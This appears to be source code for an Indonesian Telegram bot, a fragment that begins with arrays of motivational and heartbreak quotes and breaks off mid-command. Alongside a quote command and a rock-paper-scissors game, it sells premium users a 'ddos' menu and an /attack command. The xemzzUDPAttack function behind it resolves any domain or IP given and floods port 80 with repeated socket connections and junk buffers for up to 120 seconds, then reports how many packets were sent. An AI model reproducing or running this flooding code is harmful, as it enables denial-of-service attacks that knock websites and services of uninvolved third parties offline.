"ᴋᴇꜱᴇᴍᴘᴀᴛᴀɴ ɪᴛᴜ ᴍɪʀɪᴘ ꜱᴇᴘᴇʀᴛɪ ᴍᴀᴛᴀʜᴀʀɪ ᴛᴇʀʙɪᴛ. ᴋᴀʟᴀᴜ ᴋᴀᴜ ᴍᴇɴᴜɴɢɢᴜ ᴛᴇʀʟᴀʟᴜ ʟᴀᴍᴀ, ᴋᴀᴜ ʙɪꜱᴀ ᴍᴇʟᴇᴡᴀᴛᴋᴀɴɴʏᴀ.",
"ʜɪᴅᴜᴘ ɪɴɪ ᴛᴇʀᴅɪʀɪ ᴅᴀʀɪ 10 ᴘᴇʀꜱᴇɴ ᴀᴘᴀ ʏᴀɴɢ ᴛᴇʀᴊᴀᴅɪ ᴘᴀᴅᴀᴍᴜ ᴅᴀɴ 90 ᴘᴇʀꜱᴇɴ ʙᴀɢᴀɪᴍᴀɴᴀ ᴄᴀʀᴀᴍᴜ ᴍᴇɴʏɪᴋᴀᴘɪɴʏᴀ.",
"ᴀᴅᴀ ᴛɪɢᴀ ᴄᴀʀᴀ ᴜɴᴛᴜᴋ ᴍᴇɴᴄᴀᴘᴀɪ ᴋᴇꜱᴜᴋꜱᴇꜱᴀɴ ᴛᴇʀᴛɪɴɢɢɪ: ᴄᴀʀᴀ ᴘᴇʀᴛᴀᴍᴀ ᴀᴅᴀʟᴀʜ ʙᴇʀꜱɪᴋᴀᴘ ʙᴀɪᴋ. ᴄᴀʀᴀ ᴋᴇᴅᴜᴀ ᴀᴅᴀʟᴀʜ ʙᴇʀꜱɪᴋᴀᴘ ʙᴀɪᴋ. ᴄᴀʀᴀ ᴋᴇᴛɪɢᴀ ᴀᴅᴀʟᴀʜ ᴍᴇɴᴊᴀᴅɪ ʙᴀɪᴋ.",
"ᴀʟᴀꜱᴀɴ ɴᴏᴍᴏʀ ꜱᴀᴛᴜ ᴏʀᴀɴɢ ɢᴀɢᴀʟ ᴅᴀʟᴀᴍ ʜɪᴅᴜᴘ ᴀᴅᴀʟᴀʜ ᴋᴀʀᴇɴᴀ ᴍᴇʀᴇᴋᴀ ᴍᴇɴᴅᴇɴɢᴀʀᴋᴀɴ ᴛᴇᴍᴀɴ, ᴋᴇʟᴜᴀʀɢᴀ, ᴅᴀɴ ᴛᴇᴛᴀɴɢɢᴀ ᴍᴇʀᴇᴋᴀ.",
"ᴡᴀᴋᴛᴜ ʟᴇʙɪʜ ʙᴇʀʜᴀʀɢᴀ ᴅᴀʀɪᴘᴀᴅᴀ ᴜᴀɴɢ. ᴋᴀᴍᴜ ʙɪꜱᴀ ᴍᴇɴᴅᴀᴘᴀᴛᴋᴀɴ ʟᴇʙɪʜ ʙᴀɴʏᴀᴋ ᴜᴀɴɢ, ᴛᴇᴛᴀᴘɪ ᴋᴀᴍᴜ ᴛɪᴅᴀᴋ ʙɪꜱᴀ ᴍᴇɴᴅᴀᴘᴀᴛᴋᴀɴ ʟᴇʙɪʜ ʙᴀɴʏᴀᴋ ᴡᴀᴋᴛᴜ.",
"ᴘᴇɴᴇᴛᴀᴘᴀɴ ᴛᴜᴊᴜᴀɴ ᴀᴅᴀʟᴀʜ ʀᴀʜᴀꜱɪᴀ ᴍᴀꜱᴀ ᴅᴇᴘᴀɴ ʏᴀɴɢ ᴍᴇɴᴀʀɪᴋ.",
"ꜱᴀᴀᴛ ᴋɪᴛᴀ ʙᴇʀᴜꜱᴀʜᴀ ᴜɴᴛᴜᴋ ᴍᴇɴᴊᴀᴅɪ ʟᴇʙɪʜ ʙᴀɪᴋ ᴅᴀʀɪ ᴋɪᴛᴀ, ꜱᴇɢᴀʟᴀ ꜱᴇꜱᴜᴀᴛᴜ ᴅɪ ꜱᴇᴋɪᴛᴀʀ ᴋɪᴛᴀ ᴊᴜɢᴀ ᴍᴇɴᴊᴀᴅɪ ʟᴇʙɪʜ ʙᴀɪᴋ.",
"ᴘᴇʀᴛᴜᴍʙᴜʜᴀɴ ᴅɪᴍᴜʟᴀɪ ᴋᴇᴛɪᴋᴀ ᴋɪᴛᴀ ᴍᴜʟᴀɪ ᴍᴇɴᴇʀɪᴍᴀ ᴋᴇʟᴇᴍᴀʜᴀɴ ᴋɪᴛᴀ ꜱᴇɴᴅɪʀɪ.",
"ᴊᴀɴɢᴀɴʟᴀʜ ᴘᴇʀɴᴀʜ ᴍᴇɴʏᴇʀᴀʜ ᴋᴇᴛɪᴋᴀ ᴀɴᴅᴀ ᴍᴀꜱɪʜ ᴍᴀᴍᴘᴜ ʙᴇʀᴜꜱᴀʜᴀ ʟᴀɢɪ. ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴋᴀᴛᴀ ʙᴇʀᴀᴋʜɪʀ ꜱᴀᴍᴘᴀɪ ᴀɴᴅᴀ ʙᴇʀʜᴇɴᴛɪ ᴍᴇɴᴄᴏʙᴀ.",
"ᴋᴇᴍᴀᴜᴀɴ ᴀᴅᴀʟᴀʜ ᴋᴜɴᴄɪ ꜱᴜᴋꜱᴇꜱ. ᴏʀᴀɴɢ-ᴏʀᴀɴɢ ꜱᴜᴋꜱᴇꜱ, ʙᴇʀᴜꜱᴀʜᴀ ᴋᴇʀᴀꜱ ᴀᴘᴀ ᴘᴜɴ ʏᴀɴɢ ᴍᴇʀᴇᴋᴀ ʀᴀꜱᴀᴋᴀɴ ᴅᴇɴɢᴀɴ ᴍᴇɴᴇʀᴀᴘᴋᴀɴ ᴋᴇɪɴɢɪɴᴀɴ ᴍᴇʀᴇᴋᴀ ᴜɴᴛᴜᴋ ᴍᴇɴɢᴀᴛᴀꜱɪ ꜱɪᴋᴀᴘ ᴀᴘᴀᴛɪꜱ, ᴋᴇʀᴀɢᴜᴀɴ ᴀᴛᴀᴜ ᴋᴇᴛᴀᴋᴜᴛᴀɴ.",
"ᴊᴀɴɢᴀɴʟᴀʜ ᴘᴇʀɴᴀʜ ᴍᴇɴʏᴇʀᴀʜ ᴋᴇᴛɪᴋᴀ ᴀɴᴅᴀ ᴍᴀꜱɪʜ ᴍᴀᴍᴘᴜ ʙᴇʀᴜꜱᴀʜᴀ ʟᴀɢɪ. ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴋᴀᴛᴀ ʙᴇʀᴀᴋʜɪʀ ꜱᴀᴍᴘᴀɪ ᴀɴᴅᴀ ʙᴇʀʜᴇɴᴛɪ ᴍᴇɴᴄᴏʙᴀ.",
"ᴋᴇᴍᴀᴜᴀɴ ᴀᴅᴀʟᴀʜ ᴋᴜɴᴄɪ ꜱᴜᴋꜱᴇꜱ. ᴏʀᴀɴɢ-ᴏʀᴀɴɢ ꜱᴜᴋꜱᴇꜱ, ʙᴇʀᴜꜱᴀʜᴀ ᴋᴇʀᴀꜱ ᴀᴘᴀ ᴘᴜɴ ʏᴀɴɢ ᴍᴇʀᴇᴋᴀ ʀᴀꜱᴀᴋᴀɴ ᴅᴇɴɢᴀɴ ᴍᴇɴᴇʀᴀᴘᴋᴀɴ ᴋᴇɪɴɢɪɴᴀɴ ᴍᴇʀᴇᴋᴀ ᴜɴᴛᴜᴋ ᴍᴇɴɢᴀᴛᴀꜱɪ ꜱɪᴋᴀᴘ ᴀᴘᴀᴛɪꜱ, ᴋᴇʀᴀɢᴜᴀɴ ᴀᴛᴀᴜ ᴋᴇᴛᴀᴋᴜᴛᴀɴ.",
"ʜᴀʟ ᴘᴇʀᴛᴀᴍᴀ ʏᴀɴɢ ᴅɪʟᴀᴋᴜᴋᴀɴ ᴏʀᴀɴɢ ꜱᴜᴋꜱᴇꜱ ᴀᴅᴀʟᴀʜ ᴍᴇᴍᴀɴᴅᴀɴɢ ᴋᴇɢᴀɢᴀʟᴀɴ ꜱᴇʙᴀɢᴀɪ ꜱɪɴʏᴀʟ ᴘᴏꜱɪᴛɪꜰ ᴜɴᴛᴜᴋ ꜱᴜᴋꜱᴇꜱ.",
"ᴄɪʀɪ ᴋʜᴀꜱ ᴏʀᴀɴɢ ꜱᴜᴋꜱᴇꜱ ᴀᴅᴀʟᴀʜ ᴍᴇʀᴇᴋᴀ ꜱᴇʟᴀʟᴜ ʙᴇʀᴜꜱᴀʜᴀ ᴋᴇʀᴀꜱ ᴜɴᴛᴜᴋ ᴍᴇᴍᴘᴇʟᴀᴊᴀʀɪ ʜᴀʟ-ʜᴀʟ ʙᴀʀᴜ.",
"ꜱᴜᴋꜱᴇꜱ ᴀᴅᴀʟᴀʜ ᴍᴇɴᴅᴀᴘᴀᴛᴋᴀɴ ᴀᴘᴀ ʏᴀɴɢ ᴋᴀᴍᴜ ɪɴɢɪɴᴋᴀɴ, ᴋᴇʙᴀʜᴀɢɪᴀᴀɴ ᴍᴇɴɢɪɴɢɪɴᴋᴀɴ ᴀᴘᴀ ʏᴀɴɢ ᴋᴀᴍᴜ ᴅᴀᴘᴀᴛᴋᴀɴ.",
"ᴏʀᴀɴɢ ᴘᴇꜱɪᴍɪꜱ ᴍᴇʟɪʜᴀᴛ ᴋᴇꜱᴜʟɪᴛᴀɴ ᴅɪ ꜱᴇᴛɪᴀᴘ ᴋᴇꜱᴇᴍᴘᴀᴛᴀɴ. ᴏʀᴀɴɢ ʏᴀɴɢ ᴏᴘᴛɪᴍɪꜱ ᴍᴇʟɪʜᴀᴛ ᴘᴇʟᴜᴀɴɢ ᴅᴀʟᴀᴍ ꜱᴇᴛɪᴀᴘ ᴋᴇꜱᴜʟɪᴛᴀɴ.",
"ᴋᴇʀᴀɢᴜᴀɴ ᴍᴇᴍʙᴜɴᴜʜ ʟᴇʙɪʜ ʙᴀɴʏᴀᴋ ᴍɪᴍᴘɪ ᴅᴀʀɪᴘᴀᴅᴀ ᴋᴇɢᴀɢᴀʟᴀɴ.",
"ʟᴀᴋᴜᴋᴀɴ ᴀᴘᴀ ʏᴀɴɢ ʜᴀʀᴜꜱ ᴋᴀᴍᴜ ʟᴀᴋᴜᴋᴀɴ ꜱᴀᴍᴘᴀɪ ᴋᴀᴍᴜ ᴅᴀᴘᴀᴛ ᴍᴇʟᴀᴋᴜᴋᴀɴ ᴀᴘᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴋᴀᴍᴜ ʟᴀᴋᴜᴋᴀɴ.",
"ᴏᴘᴛɪᴍɪꜱᴛɪꜱ ᴀᴅᴀʟᴀʜ ꜱᴀʟᴀʜ ꜱᴀᴛᴜ ᴋᴜᴀʟɪᴛᴀꜱ ʏᴀɴɢ ʟᴇʙɪʜ ᴛᴇʀᴋᴀɪᴛ ᴅᴇɴɢᴀɴ ᴋᴇꜱᴜᴋꜱᴇꜱᴀɴ ᴅᴀɴ ᴋᴇʙᴀʜᴀɢɪᴀᴀɴ ᴅᴀʀɪᴘᴀᴅᴀ ʏᴀɴɢ ʟᴀɪɴ.",
"ᴘᴇɴɢʜᴀʀɢᴀᴀɴ ᴘᴀʟɪɴɢ ᴛɪɴɢɢɪ ʙᴀɢɪ ꜱᴇᴏʀᴀɴɢ ᴘᴇᴋᴇʀᴊᴀ ᴋᴇʀᴀꜱ ʙᴜᴋᴀɴʟᴀʜ ᴀᴘᴀ ʏᴀɴɢ ᴅɪᴀ ᴘᴇʀᴏʟᴇʜ ᴅᴀʀɪ ᴘᴇᴋᴇʀᴊᴀᴀɴ ɪᴛᴜ, ᴛᴀᴘɪ ꜱᴇʙᴇʀᴀᴘᴀ ʙᴇʀᴋᴇᴍʙᴀɴɢ ɪᴀ ᴅᴇɴɢᴀɴ ᴋᴇʀᴊᴀ ᴋᴇʀᴀꜱɴʏᴀ ɪᴛᴜ.",
"ᴄᴀʀᴀ ᴛᴇʀʙᴀɪᴋ ᴜɴᴛᴜᴋ ᴍᴇᴍᴜʟᴀɪ ᴀᴅᴀʟᴀʜ ᴅᴇɴɢᴀɴ ʙᴇʀʜᴇɴᴛɪ ʙᴇʀʙɪᴄᴀʀᴀ ᴅᴀɴ ᴍᴜʟᴀɪ ᴍᴇʟᴀᴋᴜᴋᴀɴ.",
"ᴋᴇɢᴀɢᴀʟᴀɴ ᴛɪᴅᴀᴋ ᴀᴋᴀɴ ᴘᴇʀɴᴀʜ ᴍᴇɴʏᴜꜱᴜʟ ᴊɪᴋᴀ ᴛᴇᴋᴀᴅ ᴜɴᴛᴜᴋ ꜱᴜᴋꜱᴇꜱ ᴄᴜᴋᴜᴘ ᴋᴜᴀᴛ."
];
const galau = [
    "Gak salah kalo aku lebih berharap sama orang yang lebih pasti tanpa khianati janji-janji",
    "Kalau aku memang tidak sayang sama kamu ngapain aku mikirin kamu. Tapi semuanya kamu yang ngganggap aku gak sayang sama kamu",
    "Jangan iri dan sedih jika kamu tidak memiliki kemampuan seperti yang orang miliki. Yakinlah orang lain juga tidak memiliki kemampuan sepertimu",
    "Hanya kamu yang bisa membuat langkahku terhenti, sambil berkata dalam hati mana bisa aku meninggalkanmu",
    "Tetap tersenyum walaluku masih dibuat menunggu dan rindu olehmu, tapi itu demi kamu",
    "Tak semudah itu melupakanmu",
    "Secuek-cueknya kamu ke aku, aku tetap sayang sama kamu karena kamu telah menerima aku apa adanya",
    "Aku sangat bahagia jika kamu bahagia didekatku, bukan didekatnya",
    "Jadilah diri sendiri, jangan mengikuti orang lain, tetapi tidak sanggup untuk menjalaninya",
    "Cobalah terdiam sejenak untuk memikirkan bagaimana caranya agar kita dapat menyelesaikan masalah ini bersama-sama",
    "Bisakah kita tidak bermusuhan setelah berpisah, aku mau kita seperti dulu sebelum kita jadian yang seru-seruan bareng, bercanda dan yang lainnya",
    "Aku ingin kamu bisa langgeng sama aku dan yang aku harapkan kamu bisa jadi jodohku",
    "Cinta tak bisa dijelaskan dengan kata-kata saja, karena cinta hanya mampu dirasakan oleh hati",
    "Masalah terbesar dalam diri seseorang adalah tak sanggup melawan rasa takutnya",
    "Selamat pagi buat orang yang aku sayang dan orang yang membenciku, semoga hari ini hari yang lebih baik daripada hari kemarin buat aku dan kamu",
    "Jangan menyerah dengan keadaanmu sekarang, optimis karena optimislah yang bikin kita kuat",
    "Kepada pria yang selalu ada di doaku aku mencintaimu dengan tulus apa adanya",
    "Tolong jangan pergi saat aku sudah sangat sayang padamu",
    "Coba kamu yang berada diposisiku, lalu kamu ditinggalin gitu aja sama orang yang lo sayang banget",
    "Aku takut kamu kenapa-napa, aku panik jika kamu sakit, itu karena aku cinta dan sayang padamu",
    "Sakit itu ketika cinta yang aku beri tidak kamu hargai",
    "Kamu tiba-tiba berubah tanpa sebab tapi jika memang ada sebabnya kamu berubah tolong katakan biar saya perbaiki kesalahan itu",
    "Karenamu aku jadi tau cinta yang sesungguhnya",
    "Senyum manismu sangatlah indah, jadi janganlah sampai kamu bersedih",
    "Berawal dari kenalan, bercanda bareng, ejek-ejekan kemudian berubah menjadi suka, nyaman dan akhirnya saling sayang dan mencintai",
    "Tersenyumlah pada orang yang telah menyakitimu agar sia tau arti kesabaran yang luar biasa",
    "Aku akan ingat kenangan pahit itu dan aku akan jadikan pelajaran untuk masa depan yang manis",
    "Kalau memang tak sanggup menepati janjimu itu setidaknya kamu ingat dan usahakan jagan membiarkan janjimu itu sampai kau lupa",
    "Hanya bisa diam dan berfikir Kenapa orang yang setia dan baik ditinggalin yang nakal dikejar-kejar giliran ditinggalin bilangnya laki-laki itu semuanya sama",
    "Walaupun hanya sesaat saja kau membahagiakanku tapi rasa bahagia yang dia tidak cepat dilupakan",
    "Aku tak menyangka kamu pergi dan melupakan ku begitu cepat",
    "Jomblo gak usah diam rumah mumpung malam minggu ya keluar jalan lah kan jomblo bebas bisa dekat sama siapapun pacar orang mantan sahabat bahkan sendiri atau bareng setan pun bisa",
    "Kamu adalah teman yang selalu di sampingku dalam keadaan senang maupun susah Terimakasih kamu selalu ada di sampingku",
    "Aku tak tahu sebenarnya di dalam hatimu itu ada aku atau dia",
    "Tak mudah melupakanmu karena aku sangat mencintaimu meskipun engkau telah menyakiti aku berkali-kali",
    "Hidup ini hanya sebentar jadi lepaskan saja mereka yang menyakitimu Sayangi Mereka yang peduli padamu dan perjuangan mereka yang berarti bagimu",
    "Tolong jangan pergi meninggalkanku aku masih sangat mencintai dan menyayangimu",
    "Saya mencintaimu dan menyayangimu jadi tolong jangan engkau pergi dan meninggalkan ku sendiri",
    "Saya sudah cukup tahu bagaimana sifatmu itu kamu hanya dapat memberikan harapan palsu kepadaku",
    "Aku berusaha mendapatkan cinta darimu tetapi Kamunya nggak peka",
    "Aku bangkit dari jatuh ku setelah kau jatuhkan aku dan aku akan memulainya lagi dari awal Tanpamu",
    "Mungkin sekarang jodohku masih jauh dan belum bisa aku dapat tapi aku yakin jodoh itu Takkan kemana-mana dan akan ku dapatkan",
    "Datang aja dulu baru menghina orang lain kalau memang dirimu dan lebih baik dari yang kau hina",
    "Membelakanginya mungkin lebih baik daripada melihatnya selingkuh didepan mata sendiri",
    "Bisakah hatimu seperti angsa yang hanya setia pada satu orang saja",
    "Aku berdiri disini sendiri menunggu kehadiran dirimu",
    "Aku hanya tersenyum padamu setelah kau menyakitiku agar kamu tahu arti kesabaran",
    "Maaf aku lupa ternyata aku bukan siapa-siapa",
    "Untuk memegang janjimu itu harus ada buktinya jangan sampai hanya janji palsu",
    "Aku tidak bisa selamanya menunggu dan kini aku menjadi ragu Apakah kamu masih mencintaiku",
    "Jangan buat aku terlalu berharap jika kamu tidak menginginkanku",
    "Lebih baik sendiri daripada berdua tapi tanpa kepastian",
    "Pergi bukan berarti berhenti mencintai tapi kecewa dan lelah karena harus berjuang sendiri",
    "Bukannya aku tidak ingin menjadi pacarmu Aku hanya ingin dipersatukan dengan cara yang benar",
    "Akan ada saatnya kok aku akan benar-benar lupa dan tidak memikirkan mu lagi",
    "Kenapa harus jatuh cinta kepada orang yang tak bisa dimiliki",
    "Jujur aku juga memiliki perasaan terhadapmu dan tidak bisa menolakmu tapi aku juga takut untuk mencintaimu",
    "Maafkan aku sayang tidak bisa menjadi seperti yang kamu mau",
    "Jangan memberi perhatian lebih seperti itu cukup biasa saja tanpa perlu menimbulkan rasa",
    "Aku bukan mencari yang sempurna tapi yang terbaik untukku",
    "Sendiri itu tenang tidak ada pertengkaran kebohongan dan banyak aturan",
    "Cewek strong itu adalah yang sabar dan tetap tersenyum meskipun dalam keadaan terluka",
    "Terima kasih karena kamu aku menjadi lupa tentang masa laluku",
    "Cerita cinta indah tanpa masalah itu hanya di dunia dongeng saja",
    "Kamu tidak akan menemukan apa-apa di masa lalu Yang ada hanyalah penyesalan dan sakit hati",
    "Mikirin orang yang gak pernah mikirin kita itu emang bikin gila",
    "Dari sekian lama menunggu apa yang sudah didapat",
    "Perasaan Bodo gue adalah bisa jatuh cinta sama orang yang sama meski udah disakiti berkali-kali",
    "Yang sendiri adalah yang bersabar menunggu pasangan sejatinya",
    "Aku terlahir sederhana dan ditinggal sudah biasa",
    "Aku sayang kamu tapi aku masih takut untuk mencintaimu",
    "Bisa berbagi suka dan duka bersamamu itu sudah membuatku bahagia",
    "Aku tidak pernah berpikir kamu akan menjadi yang sementara",
    "Jodoh itu bukan seberapa dekat kamu dengannya tapi seberapa yakin kamu dengan Allah",
    "Jangan paksa aku menjadi cewek seperti seleramu",
    "Hanya yang sabar yang mampu melewati semua kekecewaan",
    "Balikan sama kamu itu sama saja bunuh diri dan melukai perasaan ku sendiri",
    "Tak perlu membalas dengan menyakiti biar Karma yang akan urus semua itu",
    "Aku masih ingat kamu tapi perasaanku sudah tidak sakit seperti dulu",
    "Punya kalimat sendiri & mau ditambahin? chat *.owner*"
];
// Fungsi random
function pickRandom(list) {
  if (!Array.isArray(list) || list.length === 0) {
    return "Motivasi belum tersedia 💪";
  }
  return list[Math.floor(Math.random() * list.length)];
}

// Handler command /motivasi
bot.onText(/^\/motivasi$/, (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;

  // Cek premium
  if (!premUsers.includes(userId)) {
    return bot.sendMessage(
      chatId,
      `
<pre>
─────────────────────────────────────
        ❌ AKSES DITOLAK
Kamu belum punya akses premium.
Silakan hubungi owner.
Add dulu ke @Winz_ofcial 🙏
─────────────────────────────────────
</pre>
      `,
      { parse_mode: "HTML" }
    );
  }

  // User premium dapat quote
  const bacotan = pickRandom(motivasi);
  bot.sendMessage(chatId, bacotan);
});


bot.onText(/^\/suit$/, async (msg) => {
const chatId = msg.chat.id;
const userId= msg.from.id;
         if (!premUsers.includes(userId)) {
    return bot.sendMessage(
      chatId,
      `
<pre>
─────────────────────────────────────
        ❌ AKSES DITOLAK
Kamu belum punya akses premium.
Silakan hubungi owner.
Add dulu ke @Winz_ofcial 🙏
─────────────────────────────────────
</pre>
      `,
      { parse_mode: "HTML" }
    );
  }
  const userName = msg.from.first_name || "Pengguna";

  const options = {
    reply_markup: {
      inline_keyboard: [
        [
          { text: "🪨 Batu", callback_data: "suit_batu" },
          { text: "✂️ Gunting", callback_data: "suit_gunting" },
          { text: "📄 Kertas", callback_data: "suit_kertas" },
        ],
      ],
    },
  };

  await bot.sendMessage(chatId, `👊 Hai ${userName}! Pilih tanganmu untuk bermain suit:`, options);
});

bot.on("callback_query", async (query) => {
    try {
        const chatId = query.message.chat.id;
        const userId = query.from.id; // siap dipakai kalau mau cek akses
        const data = query.data;

        // Hentikan loading Telegram
        await bot.answerCallbackQuery(query.id);

        if (data === "merusak_webelegal") {
            const text = `
<pre>
📦 MENU ddos WINZ
━━━━━━━━━━━━━━━━━━━━
🛠 Command tersedia:
/attack untuk ddos 
━━━━━━━━━━━━━━━━━━━━
Klik command untuk pakai
</pre>
            `;

            await bot.sendPhoto(chatId, botPhoto, {
                caption: text,
                parse_mode: "HTML",
                reply_markup: {
                    inline_keyboard: [
                        [
                            { text: "⬅️ Kembali", callback_data: "merusak_webelegal" }
                        ]
                    ]
                }
            });
        }

    } catch (err) {
        console.error("CALLBACK ERROR:", err);
    }
});



// ===============================
// /attack [target] [durasi]
// ===============================
bot.onText(/^\/attack(?:\s+(.+)\s+(\d+))?$/i, async (msg, match) => {
    const chatId = msg.chat.id;
    const userId = String(msg.from.id);

    const target = match[1];
    const duration = Number(match[2]);

    // JIKA TIDAK ADA PARAMETER
    if (!target || !duration) {
        return bot.sendMessage(
            chatId,
            `
<pre>
❌ FORMAT SALAH

📌 CARA PAKAI:
/attack &lt;target&gt; &lt;durasi&gt;

📝 KETERANGAN:
- target  : domain / IP tujuan
- durasi  : waktu (detik)
- minimal : 1 detik
- maksimal: 120 detik

📎 CONTOH:
/attack example.com 60
/attack 1.1.1.1 30

ℹ️ Catatan:
• Fitur ini hanya untuk user premium
• Tunggu sampai attack selesai sebelum menjalankan lagi
</pre>
            `,
            { parse_mode: "HTML" }
        );
    }

    // CEK PREMIUM
    if (!premUsers.map(String).includes(userId)) {
        return bot.sendMessage(
            chatId,
            `
<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum premium
Hubungi @Winz_ofcial
────────────────────────
</pre>
            `,
            { parse_mode: "HTML" }
        );
    }

    // CEK STATUS ATTACK
    if (xemzzAttackActive) {
    return bot.sendMessage(chatId, "❌ Attack masih berjalan");
}
    // CEK DURASI
    if (duration < 1 || duration > 120) {
        return bot.sendMessage(
            chatId,
            "❌ Durasi harus antara 1–120 detik."
        );
    }

    // EKSEKUSI ATTACK
    try {
        await xemzzUDPAttack(target.trim(), duration, chatId, bot);
    } catch (err) {
        console.error("ATTACK ERROR:", err);
        await bot.sendMessage(
            chatId,
            `❌ Attack gagal\n${err.message}`
        );
    }
});

let xemzzServerIP = 'Checking...';
let xemzzServerSpeed = 'Testing...';
let xemzzAttackActive = false;

const xemzzGetServerIP = () => {
    return new Promise((resolve) => {
        const http = require('http');
        const options = {
            hostname: 'api.ipify.org',
            port: 80,
            path: '/',
            method: 'GET',
            timeout: 5000
        };

        const req = http.request(options, (res) => {
            let data = '';
            res.on('data', (chunk) => data += chunk);
            res.on('end', () => resolve(data.trim()));
        });

        req.on('error', () => resolve('Unknown IP'));
        req.end();
    });
};

const xemzzTestServerSpeed = () => {
    return new Promise((resolve) => {
        const start = Date.now();
        const http = require('http');
        const req = http.request({
            hostname: 'google.com',
            port: 80,
            method: 'HEAD'
        }, () => {
            const speed = Date.now() - start;
            resolve(`${speed}ms`);
        });
        
        req.on('error', () => resolve('Timeout'));
        req.setTimeout(5000, () => resolve('Timeout'));
        req.end();
    });
};

const xemzzResolveDomain = (domain) => {
    return new Promise((resolve) => {
        dns.lookup(domain, (err, address) => {
            if (err) {
                resolve(null);
            } else {
                resolve(address);
            }
        });
    });
};
const xemzzUDPAttack = async (target, duration, chatId) => {
    return new Promise((resolve) => {
        let xemzzPacketsSent = 0;
        let xemzzSuccessfulPackets = 0;
        const xemzzStartTime = Date.now();
        const xemzzEndTime = xemzzStartTime + (duration * 1000);
        const xemzzThreads = 50;
        const xemzzPort = 80;

        let xemzzTargetIP = target;
        let xemzzTargetDomain = '';

        bot.sendMessage(chatId, `<blockquote>🚀 Xemzz Starting UDP Attack...
🎯 Target: ${target}
⏰ Duration: ${duration} seconds
🧵 Threads: ${xemzzThreads}
🔧 Port: ${xemzzPort}
🌐 Using IP: ${xemzzServerIP}</blockquote>`, {
            parse_mode: 'HTML'
        });

        const xemzzResolveTarget = async () => {
            if (target.includes('://')) {
                try {
                    const url = new URL(target);
                    xemzzTargetDomain = url.hostname;
                    const resolvedIP = await xemzzResolveDomain(url.hostname);
                    if (resolvedIP) {
                        xemzzTargetIP = resolvedIP;
                    }
                } catch (error) {
                    xemzzTargetDomain = target;
                    const resolvedIP = await xemzzResolveDomain(target);
                    if (resolvedIP) {
                        xemzzTargetIP = resolvedIP;
                    }
                }
            } else {
                xemzzTargetDomain = target;
                const resolvedIP = await xemzzResolveDomain(target);
                if (resolvedIP) {
                    xemzzTargetIP = resolvedIP;
                }
            }
        };

        xemzzResolveTarget().then(() => {
            bot.sendMessage(chatId, `<blockquote>🔍 Xemzz Target Resolved:
🌐 Domain: ${xemzzTargetDomain || 'N/A'}
📍 IP: ${xemzzTargetIP}
⚡ Starting UDP Flood from ${xemzzServerIP}...</blockquote>`, {
                parse_mode: 'HTML'
            });

            xemzzAttackActive = true;

            const xemzzAttackInterval = setInterval(() => {
                if (Date.now() > xemzzEndTime || !xemzzAttackActive) {
                    clearInterval(xemzzAttackInterval);
                    const xemzzTotalTime = (Date.now() - xemzzStartTime) / 1000;
                    
                    const xemzzSuccessRate = xemzzPacketsSent > 0 ? 
                        ((xemzzSuccessfulPackets / xemzzPacketsSent) * 100).toFixed(2) : 0;

                    const xemzzResultText = 
`<blockquote>✅ Xemzz UDP Attack Completed!
📊 Packets Sent: ${xemzzPacketsSent}
✅ Successful: ${xemzzSuccessfulPackets}
📈 Success Rate: ${xemzzSuccessRate}%
⏱️ Duration: ${xemzzTotalTime.toFixed(2)}s
🎯 Target: ${xemzzTargetDomain || xemzzTargetIP}
📍 Target IP: ${xemzzTargetIP}
🌐 Your Server IP: ${xemzzServerIP}
🧵 Threads: ${xemzzThreads}
🔧 Port: ${xemzzPort}</blockquote>`;

                    const xemzzResultKeyboard = {
                        reply_markup: {
                            inline_keyboard: [
                                [{ text: "CHECK HOST", url: `https://check-host.net/check-http?host=${encodeURIComponent(xemzzTargetDomain || xemzzTargetIP)}` }],
                                [{ text: "DEVELOPER", url: "https://t.me/Winz_ofcial" }]
                            ]
                        }
                    };

                    bot.sendMessage(chatId, xemzzResultText, {
                        parse_mode: 'HTML',
                        reply_markup: xemzzResultKeyboard.reply_markup
                    });

                    xemzzAttackActive = false;
                    resolve();
                    return;
                }

                for (let xemzzI = 0; xemzzI < xemzzThreads; xemzzI++) {
                    xemzzPacketsSent++;

                    try {
                        const xemzzSocket = new net.Socket();
                        
                        xemzzSocket.connect(xemzzPort, xemzzTargetIP, () => {
                            xemzzSuccessfulPackets++;
                            const xemzzBuffer = Buffer.alloc(1024);
                            xemzzSocket.write(xemzzBuffer);
                            xemzzSocket.destroy();
                        });

                        xemzzSocket.on('error', () => {
                            xemzzSocket.destroy();
                        });

                        xemzzSocket.setTimeout(2000, () => {
                            xemzzSocket.destroy();
                        });

                    } catch (xemzzError) {
                    }
                }
            }, 10);
        });
    });
};

bot.onText(/\/unban(?:\s(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;

  try {
    // Cek akses premium, pakai senderId bukan userId dari input
    if (!premUsers.includes(senderId)) {
      return bot.sendMessage(
        chatId,
        `<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum premium
Hubungi @Winz_ofcial
────────────────────────
</pre>`,
        { parse_mode: "HTML" }
      );
    }

    if (!match[1]) {
      return bot.sendMessage(chatId, "❌ Missing input. Please provide a user ID. Example: /unban 6843967527.");
    }

    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));

    if (bannedUsers.includes(userId)) {
      bannedUsers = bannedUsers.filter(id => id !== userId);
      saveBannedUsers();
      return bot.sendMessage(chatId, `✅ User ${userId} has been unbanned.`);
    } else {
      return bot.sendMessage(chatId, `❌ User ${userId} is not banned.`);
    }
  } catch (error) {
    console.error("Error in /unban command:", error);

    // Kirim pesan error ke chat dan ke @Winz_ofcial
    await bot.sendMessage(chatId, `⚠️ Terjadi error. Silakan hubungi @Winz_ofcial untuk bantuan.`);

    // Opsional: kirim log error ke owner/admin langsung (kalau kamu punya chatId owner)
    // const ownerChatId = YOUR_OWNER_CHAT_ID;
    // await bot.sendMessage(ownerChatId, `Error /unban:\n${error.message || error}`);

    // Jangan lempar error lagi supaya bot tetap jalan
  }
});
bot.onText(/\/creds (\d+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;

  // Cek akses premium
  if (!premUsers.includes(senderId)) {
    return bot.sendMessage(
      chatId,
      `<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum premium
Hubungi @Winz_ofcial
────────────────────────
</pre>`,
